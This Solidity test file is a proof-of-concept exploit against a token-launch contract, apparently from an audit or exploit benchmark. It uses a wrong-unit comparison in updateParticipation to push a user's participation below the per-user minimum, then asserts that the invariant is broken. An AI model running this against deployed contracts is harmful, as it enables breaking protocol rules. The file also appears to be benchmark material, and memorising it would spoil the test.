// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_184_L04_r4 is ExhibitHarness {
    bytes32 constant GROUP = keccak256("exploitGroup");
    bytes32 constant PART1 = keccak256("part1");
    bytes32 constant PART2 = keccak256("part2");
    bytes32 constant USER = keccak256("user1");
    uint256 constant MIN = 500e18;
    uint256 constant MAX = 3000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupGroup();
        _participate();
        _attack();
    }

    function _setupGroup() private {
        // tokenPriceBps = 1 (not 1e18) so currencyAmount != tokenAmount,
        // making the wrong-unit comparison in updateParticipation pass.
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: MIN,
            maxTokenAmountPerUser: MAX,
            maxTokenAllocation: 10000e18,
            finalizesAtParticipation: false,
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(GROUP, address(currency), cfg, settings);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            launchParticipationId: PART1,
            userId: USER,
            userAddress: user1,
            tokenAmount: 1000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(address(launch), 1000);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _attack() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            prevLaunchParticipationId: PART1,
            newLaunchParticipationId: PART2,
            userId: USER,
            userAddress: user1,
            tokenAmount: 100e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(user1);
        launch.updateParticipation(req, sig);

        ParticipationInfo memory info = launch.getParticipationInfo(PART2);
        assertLt(info.tokenAmount, MIN, "token amount not below min");
        assertEq(info.tokenAmount, 100e18, "wrong token amount");

        // The invariant that a user's participation must be >= minTokenAmountPerUser is broken.
        _impact("broken_invariant", 1);
    }
}
